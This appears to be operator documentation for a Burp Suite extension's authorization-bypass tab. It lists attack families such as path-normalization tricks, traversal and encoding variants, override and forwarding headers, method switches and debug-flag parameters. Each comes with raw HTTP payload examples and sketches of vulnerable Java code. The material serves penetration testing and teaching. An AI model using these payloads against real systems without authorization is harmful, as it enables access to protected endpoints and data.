# AuthZ Bypass Playbooks

The `Bypass` tab is the main authorization-bypass testing area.

The registry lives in `src/main/java/com/bypassfuzzer/burp/core/attacks/AttackRegistry.java`.

This page is meant to read like an operator guide, not a payload dump. It shows why each attack family exists, what the raw requests look like on the wire, and the kind of broken target logic each family is meant to expose.

## Why This Is In The Tool

The workflow is different from an IDOR/BOLA workflow. The tester has:

- one protected endpoint that is returning `401` or `403`
- the belief that the underlying handler is reachable if the request looks like "not that endpoint" to whichever layer is enforcing the ACL

The job of the tab is to generate variants of the same request whose bytes on the wire look different to a WAF, proxy, or route-matcher but still resolve to the same protected handler after normalization. The results answer a specific question:

"What request shape still reaches this endpoint but sidesteps the layer that said no?"

This is fundamentally a normalization-disagreement attack, not a path-traversal attack. Every variant is meant to be target-preserving — the handler still runs on the originally-requested path after server-side normalization.

## Core Flow

The Bypass tab does one thing in order, once per selected attack family:

1. take the original request as the control
2. generate attack-family-specific variants of that request
3. send each variant through the same session scaffolding (cookies, headers, rate limiting, session preflight) as the control
4. score each response against the control so the operator can see which mutations changed behavior

Per-family generation happens in `src/main/java/com/bypassfuzzer/burp/core/attacks/*Attack.java`. The path family in particular is built on top of `UrlPayloadProcessor` which expands the embedded `url_payloads.txt` file into thousands of target-preserving variants at run time.

## Target-Preserving Guarantee

For the path family the tool enforces a target-preserving contract:

- traversal payloads (`../`, `..;/`, `%2e%2e/`, etc.) are injected only at segment 0 via `PREFIX` or as a new first segment via `HEAD`. Mid-path traversal reroutes to a different endpoint, so it is skipped.
- `BETWEEN` insertion (payload becomes its own new segment between existing ones) is only used for no-op payloads (`.`, `%2e`) that normalize away harmlessly.
- auto-generated cross-encoding chains (`../..%2f`, `..;/%2e%2e%2f`) are always `PREFIX`+`HEAD` only, never mid-path.
- non-traversal payloads (matrix params, dots, suffixes) keep full per-segment fan-out because they do not reroute the request.

Result: every URL emitted still resolves to the originally requested endpoint after normalization. A 200 means the AuthZ boundary was bypassed for the target, not that a different non-protected endpoint got hit.

## Naming Scheme

- `bypass.path.*`
  Path and URL normalization disagreements between the ACL layer and the router.
- `bypass.header.*`
  Client-controlled headers that the stack trusts for identity or routing.
- `bypass.verb.*`
  HTTP method coverage gaps in authorization checks.
- `bypass.param.*`
  Debug / feature-flag style query or body parameters that downgrade auth.
- `bypass.cookie.*`
  The same class of toggles carried through cookies instead of parameters.
- `bypass.trailingslash.*` / `bypass.trailingdot.*`
  Dedicated boundary tests for terminal-character disagreements.
- `bypass.extension.*`
  File-extension routing / auth split.
- `bypass.contenttype.*`
  Parser-driven authorization branching based on declared `Content-Type`.
- `bypass.encoding.*`
  Multi-level percent-encoding disagreements.
- `bypass.protocol.*`
  Alternate HTTP version / protocol-version parsing branches.
- `bypass.case.*`
  Case-sensitivity disagreements between layers.

## Current Playbooks

---

### `bypass.path.case_variants`

Display name:
`Case Variants`

### Purpose

This playbook exists because one layer may compare path segments case-sensitively while another normalizes case before routing or looking up handlers. Per-segment case combinations up to 2⁴=16 variants and a whole-path all-upper / all-lower pass are emitted deterministically.

### Raw HTTP Examples

Starting point:

```http
GET /admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

Representative variants:

```http
GET /Admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /ADMIN HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /aDmIn HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /API/ADMIN/USERS HTTP/1.1
Host: target.example
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
if (request.path().startsWith("/admin")) {
    requireAdmin();
}

route(request.path().toLowerCase());
```

```java
// IIS default case-insensitive routing with a case-sensitive WAF rule in front
if (request.path().matches("^/admin(/.*)?$")) {
    deny();
}
```

---

### `bypass.path.per_char_encoding`

Display name:
`Per-Character Segment Encoding`

### Purpose

This playbook exists because some WAF rules match the segment text literally before URL decoding happens on the origin. Encoding individual chars of the target segment preserves the target after decoding but slips past exact-match ACLs.

Single-level (`%61`), double-level (`%2561`), and fully-encoded segment (`%61%64%6d%69%6e`) forms are emitted. Hex case is auto-expanded so `/%6a` and `/%6A` are both tried.

### Raw HTTP Examples

Starting point:

```http
GET /admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

Representative variants:

```http
GET /%61dmin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /adm%69n HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /%61%64%6d%69%6e HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /%2561dmin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
if (request.rawPath().equals("/admin")) {
    requireAdmin();
}

String decoded = urlDecode(request.rawPath());
route(decoded);
```

```java
// WAF regex matches the literal request line
if (request.line().matches(".*\\s/admin\\s.*")) {
    deny();
}
// Application server decodes %61 -> a before dispatching
```

---

### `bypass.path.double_encoding`

Display name:
`Double-Encoded + Decoder-Case`

### Purpose

This playbook exists because some stacks percent-decode the request path exactly once, others decode twice, and some decode at different points. Crucially, some decoders are case-sensitive on the inner hex: React for example treats `%252F` (uppercase F) differently from `%252f` (lowercase f). The file and the auto-expander emit both upper and lower hex case of every double-encoded payload.

### Raw HTTP Examples

```http
GET /%252Fadmin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /%252fadmin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /%252E%252E%252Fadmin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /%25%32%66admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
// Rewrite layer decodes once, AuthZ checks the single-decoded form
String onceDecoded = urlDecode(request.rawPath());
if (onceDecoded.equals("/admin")) {
    requireAdmin();
}

// Downstream router decodes a second time
return handlerRouter.dispatch(urlDecode(onceDecoded));
```

---

### `bypass.path.head_traversal`

Display name:
`HEAD-Insert Traversal`

### Purpose

This playbook exists because a WAF that regex-matches `/admin` exactly sees `/..;/admin` or `/../admin` as a different path, while the origin's normalizer collapses the leading traversal and the handler still runs on `/admin`. The traversal payload is inserted as a new first segment only — never mid-path — to preserve the target endpoint.

### Raw HTTP Examples

```http
GET /..;/admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /../admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /%2e%2e/admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /%c0%ae%c0%ae/admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
// ACL layer treats the raw path as opaque
if (request.rawPath().startsWith("/admin")) {
    deny();
}

// Router normalizes ../../ away before dispatching
return router.dispatch(normalize(request.rawPath()));
```

---

### `bypass.path.sacrificial_prefix`

Display name:
`Sacrificial-Prefix Segment + Traversal`

### Purpose

This playbook exists because a WAF that regex-matches `/admin` may not match `/x/../admin` — yet both resolve to `/admin` on the origin after normalization. Using a "whitelist-friendly" placeholder segment (`/static/../admin`, `/public/../admin`, `/assets/../admin`) compounds the bypass: frameworks often explicitly exempt those asset-serving prefixes from AuthZ middleware, so the ACL check is skipped entirely before the normalizer runs.

### Raw HTTP Examples

Anonymous placeholder:

```http
GET /x/../admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /x;/../admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /x%2f..%2fadmin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

WAF-whitelist prefixes (the real bypass shape):

```http
GET /static/../admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /public/../admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /assets/../admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
// AuthZ middleware runs only on paths not matching the static prefix
if (!request.path().startsWith("/static/")
        && !request.path().startsWith("/public/")) {
    requireAuth(request);
}

// Dispatcher normalizes /static/../admin to /admin and runs the admin handler
return router.dispatch(normalize(request.path()));
```

```java
// Simpler shape: WAF regex never matches because the raw line starts with /x/
if (request.line().matches(".*\\s/admin\\s.*")) {
    deny();
}
```

---

### `bypass.path.matrix_suffix`

Display name:
`Matrix Parameter / Session-ID Suffix`

### Purpose

This playbook exists because Tomcat, Jetty, and Spring strip `;foo=bar`-style matrix parameters off each segment before routing, so the handler still runs on `/admin`. A WAF that regex-matches the literal path string sees `/admin;jsessionid=X` and often fails to match its `/admin` rule. Suffix-only injection keeps the target segment intact.

### Raw HTTP Examples

```http
GET /admin;jsessionid=1 HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin;foo=bar HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin%3bjsessionid=1 HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin; HTTP/1.1
Host: target.example
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
// WAF ACL with exact-match regex
if (request.path().equals("/admin")) {
    deny();
}

// Servlet container strips ;jsessionid= and dispatches to the admin handler
servletContainer.service(request);
```

---

### `bypass.path.trailing_variations`

Display name:
`Trailing Variations`

### Purpose

This playbook exists because `/admin` and `/admin/` do not always pass through the same normalization or authorization logic. Many frameworks add a trailing slash behind the scenes and route both forms to the same handler, but the ACL often matches only one. Trailing-dot, trailing-whitespace, and trailing-control-byte variants probe the same disagreement.

### Raw HTTP Examples

```http
GET /admin/ HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin. HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin/. HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin%20 HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin%09 HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin%00 HTTP/1.1
Host: target.example
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
if ("/admin".equals(request.path())) {
    requireAdmin();
}

return router.dispatch(stripTrailingSlash(normalize(request.path())));
```

---

### `bypass.path.between_noop`

Display name:
`Between-Segment No-Op Markers`

### Purpose

This playbook exists because some normalizers and some ACL regex engines disagree on whether a `.` segment is meaningful. Inserting current-directory markers (`.`, `%2e`) as their own segments between existing ones preserves the target path after normalization but changes the byte shape the ACL sees. Because `.` and `%2e` are no-ops, this is the only payload family that safely supports `BETWEEN` insertion at every position.

### Raw HTTP Examples

```http
GET /./admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin/. HTTP/1.1
Host: target.example
Cookie: session=user-session
```

For a multi-segment target:

```http
GET /api/./admin/users HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /api/admin/./users HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /%2e/admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
// ACL compares literal segments; doesn't collapse '.' before matching
if (Arrays.asList(request.path().split("/")).contains("admin")
        && !hasAdminRole(user)) {
    deny();
}

// Router resolves ./ segments transparently
route(normalize(request.path()));
```

---

### `bypass.path.cross_encoding_chains`

Display name:
`Cross-Encoding Traversal Chains`

### Purpose

This playbook exists because different layers of the stack can decode different encodings. A payload that mixes two or three encoding styles (`../..%2f`, `..;/%2e%2e%2f`) splits the normalization work across layers — the WAF decodes one form, the origin decodes the other, and neither sees the full traversal. Two-element chains (20) and three-element chains (60 all-distinct combinations) are generated at runtime from the primitives `../`, `..%2f`, `..;/`, `%2e%2e/`, `%2e%2e%2f`. Injected only as `PREFIX` or `HEAD`.

### Raw HTTP Examples

```http
GET /../..%2fadmin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /..;/%2e%2e%2fadmin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /../..%2f..;/admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /%2e%2e/..%2f../admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
// WAF only decodes %-encoding once, sees ../..%2f literally, no match against /admin
if (request.rawPath().matches(".*/admin(/|$).*")) {
    deny();
}

// Origin decodes %2f, then normalizes ../, then dispatches
return router.dispatch(urlDecode(request.rawPath()));
```

---

### `bypass.path.depth_chain`

Display name:
`Depth-Chained Traversal`

### Purpose

This playbook exists because some WAFs and proxies give up after N passes of `..` collapse and forward the leftover unchopped traversal to the origin, which keeps normalizing and lands on the target. The file carries depth-2 through depth-5 chains for every primitive, including overlong UTF-8, fullwidth Unicode, raw backslash, and encoded backslash.

### Raw HTTP Examples

```http
GET /..;/..;/..;/..;/..;/admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /..%2f..%2f..%2f..%2fadmin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /%c0%ae%c0%ae%c0%af%c0%ae%c0%ae%c0%af%c0%ae%c0%ae%c0%af/admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /..\..\..\admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
// WAF uses bounded normalization
String normalized = collapseDotDotUpToDepth(request.rawPath(), 3);
if (normalized.equals("/admin")) {
    deny();
}

// Origin normalizes fully and lands on /admin
route(fullyNormalize(request.rawPath()));
```

---

### `bypass.path.unicode_lookalike`

Display name:
`Unicode / Overlong Lookalikes`

### Purpose

This playbook exists because some decoders accept non-ASCII characters that look like, or decode to, ASCII path separators and dots. Overlong UTF-8 (`%c0%ae` for dot, `%c0%af` for slash), fullwidth Unicode (`％EF%BC%8E` for dot, `％EF%BC%8F` for slash), and mathematical lookalikes (division slash `U+2215`, fraction slash `U+2044`) are all covered.

### Raw HTTP Examples

```http
GET /%c0%af..%c0%afadmin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /%ef%bc%8f..%ef%bc%8fadmin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /%e2%88%95admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /%c0%ae%c0%ae/admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
// ACL sees exotic UTF-8 bytes and does not match /admin
if (request.rawPath().equals("/admin")) {
    deny();
}

// Older decoder accepts overlong UTF-8 and treats %c0%af as '/'
route(permissiveUtf8Decode(request.rawPath()));
```

---

### `bypass.path.splitter_via_stripped_chars`

Display name:
`Splitter via Stripped Control Chars`

### Purpose

This playbook exists because some server normalizers strip whitespace and control bytes *after* percent-decoding but *before* splitting the path. A payload like `%2e%09%2e` decodes to `.<TAB>.`, then the tab is stripped, leaving `..` — a traversal that a WAF looking at the raw or once-decoded form never sees.

This is the class of bypass where `fetch()` and other WHATWG URL parsers strip literal tabs, and many backends replicate the pattern post-decode.

### Raw HTTP Examples

```http
GET /%2e%09%2e/admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /%2f%2e%09%2e%5cadmin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /.%09./admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /%2e%0a%2e/admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
// WAF inspects the raw or once-decoded path, sees '.\t.' never ..
if (request.rawPath().contains("..")) {
    deny();
}

// Origin decodes then strips tabs/CRLF, then splits on /
String decoded = urlDecode(request.rawPath());
String stripped = decoded.replaceAll("[\\t\\n\\r]", "");
route(normalize(stripped));
```

---

### `bypass.header.original_url`

Display name:
`Override Headers`

### Purpose

This family exists because some stacks honor a client-supplied `X-Original-URL`, `X-Rewrite-URL`, or `X-Forwarded-Uri` header as the effective path, sometimes in addition to (or instead of) the actual request line. A request sent to `/` can get handled as `/admin` purely because of the header.

### Raw HTTP Examples

```http
GET / HTTP/1.1
Host: target.example
Cookie: session=user-session
X-Original-URL: /admin
```

```http
GET /public HTTP/1.1
Host: target.example
Cookie: session=user-session
X-Rewrite-URL: /admin
```

```http
GET /public HTTP/1.1
Host: target.example
Cookie: session=user-session
X-Forwarded-Uri: /admin
```

### What The Broken Target Code Might Look Like

```java
String effectivePath = request.header("X-Original-URL");
if (effectivePath == null) {
    effectivePath = request.path();
}

if (effectivePath.startsWith("/admin")) {
    return adminHandler(request);
}
```

---

### `bypass.header.forwarded_identity`

Display name:
`Identity / IP Forwarding Headers`

### Purpose

This family exists because reverse proxies often trust `X-Forwarded-For`, `X-Real-IP`, or custom IP headers, and some applications grant elevated access to requests that appear to originate internally.

### Raw HTTP Examples

```http
GET /admin HTTP/1.1
Host: target.example
Cookie: session=user-session
X-Forwarded-For: 127.0.0.1
```

```http
GET /admin HTTP/1.1
Host: target.example
Cookie: session=user-session
X-Custom-IP-Authorization: 127.0.0.1
```

```http
GET /admin HTTP/1.1
Host: target.example
Cookie: session=user-session
X-Real-IP: 10.0.0.1
```

### What The Broken Target Code Might Look Like

```java
String clientIp = request.header("X-Forwarded-For");
if ("127.0.0.1".equals(clientIp) || clientIp.startsWith("10.")) {
    skipAuthorization = true;
}
```

---

### `bypass.verb.method_switch`

Display name:
`Method Switch`

### Purpose

This playbook exists because authorization checks are often wired to one method — usually `GET` or `POST` — and the other verbs fall into a default branch without the same check. `HEAD`, `OPTIONS`, `PATCH`, `DELETE`, and `PUT` on the same path can reveal the gap.

### Raw HTTP Examples

```http
HEAD /admin/report HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
OPTIONS /admin/report HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
PATCH /admin/report HTTP/1.1
Host: target.example
Cookie: session=user-session
Content-Type: application/json

{}
```

### What The Broken Target Code Might Look Like

```java
if ("GET".equals(request.method()) && request.path().startsWith("/admin")) {
    requireAdmin(request);
}

handleRequest(request);
```

---

### `bypass.verb.method_override`

Display name:
`X-HTTP-Method-Override`

### Purpose

This playbook exists because some frameworks let the client override the effective method via a header — handy for clients behind proxies that strip verbs, but a bypass primitive when the front-end ACL keys off the wire-level method and the handler keys off the effective one.

### Raw HTTP Examples

```http
POST /admin HTTP/1.1
Host: target.example
Cookie: session=user-session
X-HTTP-Method-Override: GET
```

```http
GET /admin HTTP/1.1
Host: target.example
Cookie: session=user-session
X-Method-Override: DELETE
```

### What The Broken Target Code Might Look Like

```java
// Security filter checks the wire method
if ("GET".equals(request.method()) && request.path().startsWith("/admin")) {
    requireAdmin();
}

// Controller reads the override and dispatches accordingly
String effectiveMethod = request.header("X-HTTP-Method-Override");
if (effectiveMethod != null) {
    dispatchAs(effectiveMethod, request);
}
```

---

### `bypass.param.debug_toggle`

Display name:
`Debug / Feature-Flag Query Parameters`

### Purpose

This playbook exists because applications sometimes carry "trust me" query parameters for feature flags, developer modes, or internal previews that downgrade authorization. Adding them to an otherwise-denied request can flip the handler into a more permissive branch.

### Raw HTTP Examples

```http
GET /admin?debug=true HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin?admin=true HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin?internal=yes HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin?preview=1&access=off HTTP/1.1
Host: target.example
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
boolean debug = "true".equals(request.query("debug"));
if (debug) {
    return renderWithoutAuthChecks(request);
}
```

```java
if ("admin".equals(request.query("mode"))) {
    skipAccessControl = true;
}
```

---

### `bypass.cookie.debug_toggle`

Display name:
`Debug / Feature-Flag Cookies`

### Purpose

This playbook exists because the same trust-me-toggle pattern hides in cookie-backed flags. A cookie survives across requests, so a flag set once can bypass subsequent AuthZ checks.

### Raw HTTP Examples

```http
GET /admin HTTP/1.1
Host: target.example
Cookie: session=user-session; debug=true
```

```http
GET /admin HTTP/1.1
Host: target.example
Cookie: session=user-session; admin=yes; preview=1
```

```http
GET /admin HTTP/1.1
Host: target.example
Cookie: session=user-session; role=root
```

### What The Broken Target Code Might Look Like

```java
if ("1".equals(request.cookie("preview"))
        || "true".equals(request.cookie("debug"))) {
    bypassAuthorization();
}
```

---

### `bypass.trailingslash`

Display name:
`Trailing Slash`

### Purpose

This family exists because `/admin` and `/admin/` do not always pass through the same normalization or authorization logic. Some route-matchers add or strip the trailing slash silently and dispatch to the same handler; the ACL usually pins one form.

### Raw HTTP Examples

```http
GET /admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin/ HTTP/1.1
Host: target.example
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
if ("/admin".equals(request.path())) {
    requireAdmin();
}

route(normalizeSlash(request.path()));
```

---

### `bypass.trailingdot`

Display name:
`Trailing Dot`

### Purpose

This family exists because some host or route handling treats fully-qualified dotted forms differently from normal forms — a trailing `.` on a hostname still resolves to the same host on DNS, but a URL / proxy match can fail.

### Raw HTTP Examples

```http
GET /admin HTTP/1.1
Host: admin.internal.
Cookie: session=user-session
```

```http
GET /admin. HTTP/1.1
Host: target.example
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
if ("admin.internal".equals(request.host())) {
    requireAdmin();
}

proxyToUpstream(stripTrailingDot(request.host()));
```

---

### `bypass.extension`

Display name:
`Extension Hijack`

### Purpose

This family exists because some stacks route or authorize file-like paths differently from directory- or API-style paths. `/admin` and `/admin.json` can end up in the same handler with different AuthZ scaffolding.

### Raw HTTP Examples

```http
GET /admin.json HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin.html HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin.php HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin/application.wadl?detail=true HTTP/1.1
Host: target.example
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
if (request.path().equals("/admin")) {
    requireAdmin();
}

staticOrApiRouter.handle(request.path());
```

---

### `bypass.contenttype`

Display name:
`Content-Type Tampering`

### Purpose

This family exists because the same logical parameters can be handled differently depending on whether they arrive as form data, JSON, XML, or multipart. Switching Content-Type can route the same request through a parser branch that skips AuthZ or a validator that is more permissive.

### Raw HTTP Examples

```http
POST /admin HTTP/1.1
Host: target.example
Cookie: session=user-session
Content-Type: application/x-www-form-urlencoded

role=admin&debug=true
```

```http
POST /admin HTTP/1.1
Host: target.example
Cookie: session=user-session
Content-Type: application/json

{"role":"admin","debug":true}
```

```http
POST /admin HTTP/1.1
Host: target.example
Cookie: session=user-session
Content-Type: application/xml

<root><role>admin</role><debug>true</debug></root>
```

### What The Broken Target Code Might Look Like

```java
if (request.contentType().equals("application/x-www-form-urlencoded")) {
    validateStrictly(request.formParams());
}

Object body = parseAnyBody(request);
handle(body);
```

---

### `bypass.encoding`

Display name:
`Multi-Level Encoding Disagreement`

### Purpose

This family exists because different layers decode paths, names, or values at a different number of rounds or at different times. Same-looking payload, different meaning after decoding.

### Raw HTTP Examples

```http
GET /admin%2fpanel HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin%252fpanel HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin?role%5B0%5D=admin HTTP/1.1
Host: target.example
Cookie: session=user-session
```

```http
GET /admin?debug=%2574rue HTTP/1.1
Host: target.example
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
if (request.rawPath().contains("/admin/")) {
    deny();
}

String decodedPath = urlDecode(request.rawPath());
route(decodedPath);
```

---

### `bypass.protocol`

Display name:
`HTTP Version Switch`

### Purpose

This family exists because older or alternate HTTP parsing paths do not always enforce authorization the same way as the main middleware chain.

### Raw HTTP Examples

```http
GET /admin HTTP/1.0
Host: target.example
Cookie: session=user-session
```

```http
GET /admin HTTP/0.9
```

### What The Broken Target Code Might Look Like

```java
if ("HTTP/1.1".equals(request.protocol())) {
    applyFullMiddlewareChain(request);
} else {
    passThroughLegacyHandler(request);
}
```

---

### `bypass.case`

Display name:
`Header / Host Case Variation`

### Purpose

This family exists because one layer may compare header names, host names, or paths case-sensitively while another normalizes case first.

This is distinct from `bypass.path.case_variants`, which mutates only the request path. `bypass.case` varies case across the whole request including header names, method casing, and host.

### Raw HTTP Examples

```http
Get /admin HTTP/1.1
Host: TARGET.EXAMPLE
Cookie: session=user-session
```

```http
GET /admin HTTP/1.1
Host: target.example
X-OrIgInAl-UrL: /AdMiN
Cookie: session=user-session
```

### What The Broken Target Code Might Look Like

```java
if (!"X-Original-URL".equals(header.name())) { continue; }
```

```java
if ("target.example".equals(request.host())) {
    requireAuth();
}
route(request.host().toLowerCase());
```

## Notes For Future Additions

When adding new playbooks to the Bypass tab, prefer grouping them into one of the existing namespaces:

- `bypass.path.*`
- `bypass.header.*`
- `bypass.verb.*`
- `bypass.param.*`
- `bypass.cookie.*`
- `bypass.trailingslash.*` / `bypass.trailingdot.*`
- `bypass.extension.*`
- `bypass.contenttype.*`
- `bypass.encoding.*`
- `bypass.protocol.*`
- `bypass.case.*`

## Documentation Rule

For new Bypass playbooks, document:

- why the playbook exists
- what kinds of broken target behavior it is meant to expose
- a few raw HTTP examples
- (for path-family additions) whether the payload is target-preserving, and why. Non-target-preserving payloads belong in a generic fuzz tool, not here.
